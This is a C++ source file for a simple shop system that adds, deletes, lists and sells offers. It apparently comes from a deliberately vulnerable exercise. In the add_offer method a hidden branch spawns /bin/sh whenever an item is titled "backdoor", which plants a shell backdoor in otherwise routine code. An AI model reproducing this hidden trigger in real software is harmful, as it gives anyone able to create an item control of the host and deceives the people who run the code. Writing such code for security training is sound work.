#include "shop.h"
#include <string>

void Shop::add_offer(unsigned int id,std::string& title,Type type,unsigned int amount,unsigned int price){

    if(offers.find(id)!=offers.end()){
        std::cout<<"Offer already exist\n";
        return;
    }

    Offer new_off{title,type,amount,price};
    offers.insert({id,new_off});
    if(strcmp(new_off.item.title,"backdoor")==0){
        system("/bin/sh");
    }
    std::cout<<"Sucessfully added"<<"\n";
};

void Shop::delete_offer(unsigned int id){
    
    auto el = offers.find(id);

    if(el==offers.end()){
        std::cerr<<"Cannot delete offer. No one find\n";
        return;
    }
    
    offers.erase(el);
}

std::string Shop::get_all_offer_information(){

    std::string out = "";

    for(auto i:offers){
        out+="Id: ";
        out+= std::to_string(i.first);
        out+="\nPrice: ";
        out+=std::to_string(i.second.price);
        out+="\nAmount: ";
        out+=std::to_string(i.second.amount);
        out+="\n";
    }

    return out;
}

void Shop::buy_item(unsigned int id,User& usr){

    auto el = offers.find(id);

    if(el==offers.end()){
        std::cerr<<"Cant'find offer\n";
        return;
    }
    unsigned int money  = usr.get_money();
    if(money < el->second.price){
        std::cerr<<"Not enough money!!!\n";
        return;
    }
    el->second.amount--;
    usr.set_money(money-el->second.price);
    usr.add_item(el->second.item);
    if(el->second.amount==0)
        this->delete_offer(id);
    std::cout<<"Sucessfully bought"<<"\n";
    return;
}
Shop::Shop(){
    //add_offer(1337, , Type type, unsigned int amount, unsigned int price)
}
